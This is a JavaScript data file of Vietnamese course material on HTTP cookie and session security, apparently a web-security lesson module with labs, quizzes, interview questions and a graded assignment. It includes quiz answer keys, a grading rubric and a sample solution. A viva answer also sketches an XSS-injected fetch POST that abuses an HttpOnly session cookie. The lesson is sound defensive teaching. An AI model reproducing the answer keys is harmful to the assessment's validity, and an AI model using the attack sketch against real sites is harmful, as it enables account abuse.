        truth: 'Chưa đủ! Nếu kẻ xấu đã kịp copy giá trị `sid=s_9f82a1` trước đó, việc xóa trên trình duyệt của bạn không làm mất phiên trên máy chủ. Đăng xuất chuẩn BẮT BUỘC phải **xóa khóa `s_9f82a1` khỏi Redis/Database phía Server** đồng thời gửi `Max-Age=0` xóa phía trình duyệt.',
      },
      {
        myth: 'Cờ `Secure` nghĩa là trình duyệt sẽ tự động mã hóa nội dung bên trong Cookie để không ai đọc được.',
        truth: 'Không phải! `Secure` không hề mã hóa giá trị Cookie — nó chỉ ra lệnh cho trình duyệt **chỉ được gửi Cookie qua đường truyền `https://`** (được lớp TLS mã hóa khi đi qua mạng) chứ không bao giờ gửi qua `http://` trần.',
      },
      {
        myth: '`localStorage` an toàn hơn Cookie vì `localStorage` không tự động gửi lên Server (không bị CSRF).',
        truth: 'Cả hai có đánh đổi khác nhau: `localStorage` tuy tránh được CSRF nhưng lại **để lộ hoàn toàn cho mọi mã JavaScript đọc được** — chỉ cần dính 1 lỗi XSS nhỏ (hoặc 1 gói npm bị chèn mã độc), hacker lấy sạch Token trong `localStorage` trong 1 mili-giây! Trong khi Cookie có **`HttpOnly` + `SameSite=Lax` + `Secure`** bảo vệ tốt hơn nhiều trước cả XSS lẫn CSRF.',
      },
    ],
    references: [
      { label: 'RFC 6265 — HTTP State Management Mechanism (Cookies)', url: 'https://datatracker.ietf.org/doc/html/rfc6265' },
      { label: 'MDN — Using HTTP cookies (Complete Guide)', url: 'https://developer.mozilla.org/en-US/docs/Web/HTTP/Cookies' },
      { label: 'OWASP — Session Management Cheat Sheet', url: 'https://cheatsheetseries.owasp.org/cheatsheets/Session_Management_Cheat_Sheet.html' },
      { label: 'web.dev — SameSite cookies explained', url: 'https://web.dev/articles/samesite-cookies-explained' },
    ],
  },
  realWorld: [
    {
      app: 'Shopee / Facebook / TikTok',
      tag: 'Persistent Cookie + SameSite=Lax',
      title: 'Tại sao bấm link sản phẩm từ Zalo/Gmail vào Shopee vẫn còn nguyên đăng nhập suốt 30 ngày?',
      story:
        'Các nền tảng thương mại điện tử và mạng xã hội lớn đặt Session Cookie có thuộc tính **`Max-Age` dài** (Persistent Cookie lưu xuống ổ đĩa) kết hợp **`SameSite=Lax`**. Nhờ `Max-Age`, bạn tắt máy ngủ hôm sau mở lại vẫn còn đăng nhập; nhờ `SameSite=Lax`, khi bạn bè gửi link sản phẩm qua Zalo hay Gmail và bạn bấm vào (điều hướng top-level `GET`), trình duyệt vẫn tự đính kèm Cookie để vào thẳng giỏ hàng mua luôn — đồng thời vẫn chặn đứng mọi form `POST` lừa đảo CSRF từ trang web lạ.',
      takeaway: 'Sự kết hợp `HttpOnly; Secure; SameSite=Lax; Max-Age=...` là công thức vàng cân bằng hoàn hảo giữa bảo mật và tỷ lệ chuyển đổi mua hàng.',
    },
    {
      app: 'Ngân hàng số (Vietcombank / Techcombank Internet Banking)',
      tag: 'SameSite=Strict + Idle Timeout ngắn',
      title: 'Tại sao web ngân hàng tự động đăng xuất chỉ sau 5–15 phút không thao tác?',
      story:
        'Khác với trang bán hàng, hệ thống ngân hàng ưu tiên bảo vệ tài sản tuyệt đối lên trên sự tiện lợi: họ thường dùng **Session Cookie** (không lưu lâu xuống ổ đĩa) kết hợp **`SameSite=Strict`**, tiền tố **`__Host-`**, và thiết lập **Idle Timeout** phía Redis Session Store chỉ 5–15 phút. Ngay khi bạn rời máy đi pha cà phê quá 10 phút, khóa Session trong Redis tự hết hạn (TTL = 0) nên dù máy tính không khóa màn hình, người lạ ngồi vào cũng không thể chuyển tiền được.',
      takeaway: 'Cấu hình Cookie không có một khuôn mẫu duy nhất cho mọi web — hãy điều chỉnh `Max-Age` và `SameSite` theo đúng mức độ rủi ro nghiệp vụ.',
    },
    {
      app: 'GitHub & Các hệ thống CDN tách biệt (Cookie-free Domain)',
      tag: 'Tối ưu băng thông 4 KB',
      title: 'Tại sao ảnh trên GitHub nằm ở `avatars.githubusercontent.com` chứ không nằm ở `github.com`?',
      story:
        'Trang `github.com` chứa nhiều cookie đăng nhập và tùy chỉnh phiên. Nếu 50 ảnh đại diện trên mỗi trang Pull Request đều tải từ `github.com`, trình duyệt sẽ phải gửi kèm toàn bộ Cookie phiên lặp đi lặp lại 50 lần vô ích — vừa lãng phí băng thông Upload vừa làm tăng rủi ro bảo mật cho nội dung do người dùng tải lên. Đặt ảnh lên một tên miền hoàn toàn tách biệt (`githubusercontent.com`) vừa triệt tiêu 100% Cookie thừa trên mọi request ảnh, vừa cô lập hoàn toàn rủi ro XSS khỏi cookie phiên của `github.com`!',
      takeaway: 'Tách tài nguyên tĩnh và file người dùng tải lên sang domain riêng không ăn Cookie là bài học kinh điển về cả Hiệu năng lẫn Bảo mật.',
    },
  ],
  lab: {
    summary: 'Bật/tắt 3 lá chắn bảo mật trên mô phỏng **Cookie Inspector** phía trên để chứng kiến trực tiếp các đòn tấn công XSS/Wi-Fi/CSRF bị vô hiệu hóa, sau đó chạy server Session Login trong `labs/m2-05-session-login` và thực hành lưu/gửi Cookie bằng `curl.exe` trên Windows.',
    tools: ['Cookie Inspector', 'PowerShell', 'curl.exe', 'Node.js'],
    folderPath: 'labs/m2-05-session-login',
    steps: [
      {
        title: 'Bước 1: Thử nghiệm đủ 3 kịch bản tấn công trên Cookie Inspector',
        instruction: 'Trên mô phỏng **Cookie Inspector** phía trên, hãy lần lượt bật **`HttpOnly`**, bật **`Secure`**, và chuyển **`SameSite`** sang **`Lax`** (rồi thử **`Strict`**) để quan sát cả 3 kịch bản tấn công XSS, Nghe lén Wi-Fi và CSRF chuyển sang trạng thái An toàn.',
        expectedOutput: 'Cả 3 lá chắn bảo mật xanh lá: JS không đọc được `document.cookie`, HTTP trần không gửi Cookie, và form POST cross-site bị chặn gửi Cookie.',
      },
      {
        title: 'Bước 2: Chạy server đăng nhập bằng Session thuần trong `labs/m2-05-session-login`',
        instruction: 'Khởi chạy server mẫu (bấm **Chạy thử ngay** hoặc chạy `node solution/server.mjs` trong thư mục `labs/m2-05-session-login`) để xem header `Set-Cookie` chuẩn sinh ra khi đăng nhập.',
        command: 'node session-server.mjs',
        expectedOutput: 'Session Server đang chạy tại http://127.0.0.1:3000\nHeader trả về khi login: Set-Cookie: sid=s_9f82a1; HttpOnly; Secure; SameSite=Lax; Path=/',
      },
      {
        title: 'Bước 3: Sinh 1 mã Session ID ngẫu nhiên chuẩn mật mã 256-bit bằng Node.js `crypto`',
        instruction: 'Chạy lệnh 1 dòng dưới đây trong PowerShell để thấy cách Backend Senior sinh Session ID an toàn (tuyệt đối không dùng `Math.random()` hay số tự tăng `1, 2, 3`!).',
        command: 'node -e "const c = require(\'crypto\'); console.log(\'sid=\' + c.randomBytes(32).toString(\'hex\'))"',
        expectedOutput: 'sid=9f82a1c4d7e3b056a812f4e9c1d3b5a78e20f1c9a4b7d6e35f012a8b4c9d7e10',
        tip: '`crypto.randomBytes(32)` tạo ra 256 bit ngẫu nhiên (64 ký tự hex) — không một siêu máy tính nào có thể đoán mò được!',
      },
      {
        title: 'Bước 4: Dùng `curl.exe -c` (lưu Cookie) và `-b` (gửi lại Cookie) như một trình duyệt thu nhỏ',
        instruction: 'Dùng `curl.exe` gọi dịch vụ `httpbin.org` để nhận `Set-Cookie` và lưu vào file `cookies.txt` (`-c`), sau đó đọc lại bằng cờ `-b` ở bước tiếp theo.',
        command: 'curl.exe -i -c cookies.txt "https://httpbin.org/cookies/set/demo_sid/s_9f82a1"',
        expectedOutput: 'HTTP/2 302\nset-cookie: demo_sid=s_9f82a1; Path=/\nlocation: /cookies',
      },
      {
        title: 'Bước 5: Gửi lại Cookie đã lưu từ `cookies.txt` để chứng minh Server nhận ra bạn!',
        instruction: 'Dùng cờ `-b cookies.txt` yêu cầu `curl.exe` tự đính kèm header `Cookie:` khi gọi tới `/cookies` và xem server in đúng giá trị vừa lưu.',
        command: 'curl.exe -b cookies.txt https://httpbin.org/cookies',
        expectedOutput: '{\n  "cookies": {\n    "demo_sid": "s_9f82a1"\n  }\n}',
      },
    ],
    reflectionQuestions: [
      'Tại sao `SameSite=Strict` tuy chống CSRF mạnh nhất nhưng hầu hết các trang thương mại điện tử (Shopee, Tiki, Amazon) lại chọn `SameSite=Lax`?',
      'Nếu kẻ xấu đánh cắp được chiếc Cookie phiên của bạn trên một máy tính công cộng, làm thế nào Server có thể đá văng kẻ đó ra ngay lập tức trong vòng 1 mili-giây?',
      'Vì sao đã bật `HttpOnly` rồi nhưng lập trình viên vẫn bắt buộc phải vá triệt để lỗ hổng XSS trên toàn website?',
    ],
  },
  quiz: [
    {
      id: 'm2-05-q1',
      kind: 'single',
      prompt: 'Thuộc tính nào trên header `Set-Cookie` ngăn chặn mã JavaScript độc hại (XSS) đọc trộm giá trị cookie thông qua `document.cookie`?',
      options: ['SameSite=Strict', 'HttpOnly', 'Secure', 'Max-Age=3600'],
      correctIndex: 1,
      explanation: '`HttpOnly` khóa hoàn toàn quyền truy cập cookie từ phía JavaScript trình duyệt (`document.cookie`), khiến kẻ tấn công không thể đánh cắp chuỗi Session ID mang về server riêng.',
    },
    {
      id: 'm2-05-q2',
      kind: 'single',
      prompt: 'Thuộc tính `Secure` trên `Set-Cookie` có tác dụng chính xác là gì?',
      options: [
        'Tự động mã hóa toàn bộ giá trị Cookie bằng thuật toán AES-256 trước khi lưu xuống bộ nhớ trình duyệt',
        'Chỉ cho phép trình duyệt gửi Cookie qua kết nối `https://`, tuyệt đối không gửi qua `http://`',
        'Ngăn chặn hoàn toàn mọi mã JavaScript chạy trên trang đọc hoặc sửa đổi Cookie qua `document.cookie`',
        'Khóa chặt Cookie trong phiên làm việc hiện tại và tự động đăng xuất tài khoản sau mỗi 15 phút nghỉ',
      ],
      correctIndex: 1,
      explanation: '`Secure` ngăn chặn rò rỉ Cookie dạng chữ rõ trên mạng Wi-Fi công cộng khi người dùng vô tình truy cập liên kết `http://` không mã hóa.',
    },
    {
      id: 'm2-05-q3',
      kind: 'incident',
      context: 'Một website thương mại điện tử vừa đổi Session Cookie sang `SameSite=Strict` để tăng bảo mật. Ngay hôm sau, khách hàng đang đăng nhập sẵn phàn nàn rằng cứ bấm vào link mã giảm giá mà shop gửi trong Gmail hoặc Facebook Messenger là lại bị bắt đăng nhập lại từ đầu, khiến doanh thu tụt giảm 20%!',
      prompt: 'Nguyên nhân chính xác của sự cố UX này là gì và nên đổi sang cấu hình nào?',
      options: [
        'Do Gmail và Facebook cố tình chặn mọi Cookie từ các trang thương mại điện tử để chống theo dõi quảng cáo',
        '`SameSite=Strict` chặn Cookie ngay cả khi bấm link `GET` từ trang ngoài; nên đổi sang `SameSite=Lax`',
        'Do cờ `HttpOnly` khiến trình duyệt không thể chia sẻ thông tin đăng nhập từ trang đích sang trang nguồn',
        'Do thuộc tính `Max-Age` bị xóa mất khi chuyển sang `SameSite=Strict` nên phiên hết hạn ngay khi mở tab mới',
      ],
      correctIndex: 1,
      explanation: '`SameSite=Strict` không gửi cookie trong mọi ngữ cảnh cross-site kể cả khi khách chủ động bấm link từ email/Zalo/Facebook. Đổi sang `SameSite=Lax` vừa giữ nguyên đăng nhập mượt mà khi bấm link `GET`, vừa tiếp tục chặn đứng form `POST` lừa đảo CSRF.',
    },
    {
      id: 'm2-05-q4',
      kind: 'incident',
      context: 'Đội kiểm thử bảo mật phát hiện khi khách vãng lai chưa đăng nhập vào trang chủ, server đã phát sẵn `sid=guest_1122`. Khi khách điền mật khẩu đăng nhập thành công, server vẫn giữ nguyên mã `sid=guest_1122` cũ và chỉ gắn thêm `userId=501` vào bản ghi đó trong Redis.',
      prompt: 'Hệ thống đang mắc lỗ hổng bảo mật nào và cách vá chuẩn nhất là gì?',
      options: [
        'Lỗ hổng **Cross-Site Request Forgery**; cần thêm ngay cờ `SameSite=Strict` và token ẩn vào biểu mẫu login',
        'Lỗ hổng **Session Fixation**; phải hủy `sid` cũ và cấp mới hoàn toàn Session ID ngay sau khi đăng nhập',
        'Lỗ hổng **Cookie Tossing** từ subdomain; chỉ cần đổi tên cookie sang tiền tố `__Host-` mà giữ nguyên `sid`',
        'Không phát sinh lỗ hổng bảo mật nào vì dữ liệu phiên thật đã được lưu tách biệt và bảo vệ bên trong Redis',
      ],
      correctIndex: 1,
      explanation: 'Giữ nguyên Session ID từ trước khi đăng nhập cho phép kẻ tấn công gài sẵn `sid` biết trước để chiếm quyền tài khoản ngay khi nạn nhân đăng nhập (Session Fixation). Phải luôn regenerate Session ID mới tinh sau login.',
    },
    {
      id: 'm2-05-q5',
      kind: 'single',
      prompt: 'Điều gì sẽ xảy ra với một Cookie nếu Server trả `Set-Cookie` mà **KHÔNG đặt cả `Max-Age` lẫn `Expires`**?',
      options: [
        'Cookie mặc định trở thành bản ghi lưu vĩnh viễn trên ổ đĩa cho đến khi người dùng xóa lịch sử duyệt web',
        'Trở thành **Session Cookie**, chỉ tồn tại trong phiên hiện tại và tự xóa khi đóng toàn bộ trình duyệt',
        'Trình duyệt hiện đại coi đây là header thiếu thông số chuẩn RFC 6265 nên lập tức từ chối không lưu Cookie',
        'Trình duyệt tự động áp dụng thời hạn mặc định là 24 giờ kể từ thời điểm nhận phản hồi `Set-Cookie` đầu tiên',
      ],
      correctIndex: 1,
      explanation: 'Cookie không đặt `Max-Age` hay `Expires` là Session Cookie (tạm thời), biến mất khi kết thúc phiên trình duyệt; có `Max-Age`/`Expires` là Persistent Cookie (lưu bền bỉ xuống ổ đĩa).',
    },
    {
      id: 'm2-05-q6',
      kind: 'single',
      prompt: 'Giá trị nào sau đây là chuẩn mực an toàn nhất để lưu vào Session Cookie?',
      options: [
        'Chuỗi JSON chứa `userId`, `email` và vai trò `role` đã mã hóa Base64 để server khỏi phải truy vấn lại Redis',
        'Mật khẩu tài khoản đã băm bằng thuật toán MD5 kèm dấu thời gian đăng nhập gần nhất của thiết bị người dùng',
        'Một Session ID ngẫu nhiên chuẩn mật mã dài ≥ 128 bit dùng làm khóa tra cứu phiên trên Redis/DB',
        'Số định danh tự tăng trong cơ sở dữ liệu ghép thêm địa chỉ IP của khách để tăng tốc kiểm tra quyền truy cập',
      ],
      correctIndex: 2,
      explanation: 'Cookie nằm hoàn toàn trong tầm kiểm soát của người dùng (có thể bị xem hoặc sửa trong DevTools). Chỉ lưu 1 opaque ID ngẫu nhiên không thể đoán và giữ toàn bộ danh tính/quyền hạn ở phía Server.',
    },
  ],
  interview: [
    {
      question: 'Tại sao nếu bạn cấu hình `SameSite=None` cho Cookie, các trình duyệt hiện đại bắt buộc phải đi kèm cờ `Secure`?',
      answer:
        'Bởi vì `SameSite=None` cho phép trình duyệt đính kèm Cookie trong mọi yêu cầu từ bên thứ ba (cross-site, ví dụ nhúng iframe hay widget đa tên miền) vốn tiềm ẩn rủi ro cao bị nghe lén và rò rỉ dữ liệu người dùng. Theo chuẩn mới (RFC 6265bis), Chrome, Firefox và Safari sẽ **từ chối lưu hoàn toàn** mọi cookie khai báo `SameSite=None` mà thiếu `Secure` (bắt buộc truyền qua HTTPS).',
    },
    {
      question: 'So sánh ưu điểm và nhược điểm cốt lõi của **Session Cookie (lưu trên Redis)** so với **Stateless JWT Token** trong hệ thống lớn.',
      answer:
        '**Ưu điểm lớn nhất của Session Cookie + Redis** là khả năng **thu hồi tức thì (Instant Revocation)**: khi phát hiện tài khoản bị hack, đổi mật khẩu hay bấm "Đăng xuất khỏi mọi thiết bị", chỉ cần xóa 1 dòng trong Redis là phiên bị khóa ngay trong 1 ms; ngoài ra Cookie còn rất gọn (~32 byte) không phình kích thước khi có nhiều quyền hạn. **Nhược điểm** là mỗi request đều cần 1 lượt tra cứu Redis (tốn ~0,5–1 ms và phải vận hành cụm Redis độ sẵn sàng cao). Ngược lại, **JWT tự chứa** không cần tra DB để xác thực chữ ký nên dễ chia sẻ giữa nhiều microservice độc lập, nhưng cực kỳ khó thu hồi trước khi token tự hết hạn (nên thường phải kết hợp Access Token sống ngắn 15 phút + Refresh Token lưu trong DB/Redis).',
    },
    {
      question: 'Tiền tố `__Host-` trong tên Cookie (ví dụ `__Host-sid`) mang lại lợi ích bảo mật cụ thể gì so với đặt tên `sid` bình thường?',
      answer:
        'Cookie Prefixes là chuẩn bảo vệ ở tầng trình duyệt giúp chống tấn công **Cookie Tossing** (khi một subdomain yếu kém như `blog.shop.vn` cố ghi đè cookie độc hại lên trang chính `app.shop.vn`). Khi tên cookie bắt đầu bằng **`__Host-`**, trình duyệt chỉ chấp nhận lưu nếu thỏa mãn đồng thời 3 điều kiện sắt: (1) Có cờ `Secure` và được gửi từ `https://`, (2) Có `Path=/`, và (3) **KHÔNG** có thuộc tính `Domain` — khóa chặt cookie ở đúng duy nhất host hiện tại!',
    },
  ],
  deliverable: {
    title: 'Viết cấu hình `Set-Cookie` chuẩn Production cho 2 hệ thống: Internet Banking vs Thương mại điện tử',
    brief: `Bạn là kỹ sư chịu trách nhiệm thiết kế lớp phiên đăng nhập cho 2 sản phẩm có yêu cầu bảo mật & UX khác nhau:
1) **Web Internet Banking** (\`ebank.vcb-demo.vn\`): ưu tiên bảo mật tối đa chống CSRF và chống subdomain ghi đè, tự hết hạn sau 15 phút (900 giây).
2) **Web Thương mại điện tử** (\`shop.vn\`): giữ đăng nhập bền bỉ 7 ngày (604.800 giây), khách bấm link khuyến mãi từ Zalo/Facebook/Email vào vẫn còn nguyên đăng nhập.
Hãy viết chính xác:
- Dòng header \`Set-Cookie\` hoàn chỉnh cho từng hệ thống (có tên cookie, giá trị mẫu, đủ mọi cờ bảo mật)
- Dòng header \`Set-Cookie\` chuẩn khi người dùng bấm Đăng xuất
- Giải thích ngắn gọn lý do chọn từng thuộc tính và tại sao vẫn cần xóa khóa trên Redis khi Đăng xuất.`,
    rubric: [
      '30% Cả 2 hệ thống đều bắt buộc có đủ `HttpOnly`, `Secure` và `Path=/`, giá trị `sid` dạng ngẫu nhiên dài (không chứa `userId`/`role`)',
      '30% Phân biệt chính xác `SameSite=Strict` + `Max-Age=900` + tiền tố `__Host-` cho Ngân hàng vs `SameSite=Lax` + `Max-Age=604800` cho Web bán hàng',
      '20% Viết đúng header đăng xuất (`Max-Age=0` khớp đúng `Path` và tên cookie) kèm giải thích bắt buộc `DEL` trên Redis',
      '20% Phân tích mạch lạc sự đánh đổi giữa Bảo mật (Security) và Trải nghiệm người dùng (UX)',
    ],
    sampleSolution: `- **1) Internet Banking (\`ebank.vcb-demo.vn\`):**
  - \`Set-Cookie: __Host-sid=9f82a1c4d7e3b056a812f4e9c1d3b5a7; Path=/; Max-Age=900; HttpOnly; Secure; SameSite=Strict\`
  - *Giải thích:* Dùng tiền tố \`__Host-\` (không gán \`Domain\`) khóa chặt không cho bất kỳ subdomain nào ghi đè; \`SameSite=Strict\` chặn triệt để 100% ngữ cảnh cross-site; \`Max-Age=900\` (15 phút) kết hợp Redis Idle Timeout để tự đăng xuất khi rời máy.
- **2) Web Thương mại điện tử (\`shop.vn\`):**
  - \`Set-Cookie: __Host-sid=7c21e8f0a3b94d52c618e0a4f9b2d715; Path=/; Max-Age=604800; HttpOnly; Secure; SameSite=Lax\`
  - *Giải thích:* \`SameSite=Lax\` vẫn chặn đứng form \`POST\` giả mạo CSRF, nhưng cho phép giữ nguyên đăng nhập khi khách bấm link sản phẩm từ Zalo/Facebook/Gmail; \`Max-Age=604800\` giữ phiên 7 ngày giúp tăng trải nghiệm mua sắm.
- **3) Header khi Đăng xuất (Logout):**
  - \`Set-Cookie: __Host-sid=; Path=/; Max-Age=0; HttpOnly; Secure; SameSite=Lax\` (hoặc \`Strict\` tương ứng).
  - *Bắt buộc phía Server:* Phải gọi \`DEL sid\` trên **Redis Session Store** ngay lập tức — nếu chỉ gửi \`Max-Age=0\` xóa trên trình duyệt, kẻ gian đã copy chuỗi \`sid\` trước đó vẫn tiếp tục dùng được phiên cho tới khi hết hạn!`,
  },
  viva: [
    {
      role: 'Tech Lead',
      question: 'So sánh ưu điểm lớn nhất của Session Cookie lưu trong Redis so với JWT tự chứa (stateless token) khi xây dựng tính năng "Đăng xuất khỏi mọi thiết bị"?',
      expectedPoints: 'Với Session Cookie + Redis, mỗi thiết bị tương ứng 1 khóa trong Redis (có thể gộp theo danh sách `user_sessions:{userId}`). Khi bấm "Đăng xuất khỏi mọi thiết bị", chỉ cần xóa toàn bộ khóa đó trong Redis là mọi thiết bị bị thu hồi quyền ngay trong < 1 ms! Còn JWT tự chứa không thể tự hủy trước hạn `exp` trừ khi phải xây thêm blacklist trên Redis (lúc đó lại mất tính hoàn toàn stateless).',
    },
    {
      role: 'Security Lead',
      question: 'Nếu một trang web đã đặt `HttpOnly` cho Cookie phiên, nhưng trang vẫn bị lỗi XSS, kẻ tấn công có còn gây hại được cho tài khoản nạn nhân không?',
      expectedPoints: 'CÓ! Dù `HttpOnly` ngăn kẻ tấn công đọc trộm chuỗi `sid` mang về máy riêng để dùng lâu dài, đoạn mã JS độc hại đang chạy ngay bên trong trình duyệt nạn nhân vẫn có thể gọi `fetch("/api/transfer", { method: "POST", body: ... })` và trình duyệt sẽ **TỰ ĐỘNG đính kèm Cookie `HttpOnly`** đó theo request! Do đó `HttpOnly` là lớp giảm nhẹ thiệt hại bắt buộc nhưng vẫn phải vá triệt để XSS và bật `CSP`.',
    },
    {
      role: 'SRE / Vận hành',
      question: 'Điều gì sẽ xảy ra với toàn bộ khách hàng đang mua sắm nếu cụm Redis lưu Session bị khởi động lại mà không bật lưu trữ bền vững (persistence) hoặc không có bản sao dự phòng (Replica)?',
      expectedPoints: 'Toàn bộ bảng ánh xạ `sid → user` trong RAM Redis biến mất sạch → hàng trăm nghìn người dùng đang mua hàng đồng loạt bị đăng xuất (nhận `401`) và mất sạch phiên làm việc cùng một lúc, sau đó cơn bão người dùng bấm đăng nhập lại ồ ạt (Login Storm) có thể đánh sập tiếp Database xác thực! Cần cấu hình Redis HA (Sentinel/Cluster + Replication + AOF persistence) và giám sát chặt bộ nhớ Redis.',
    },
  ],
};
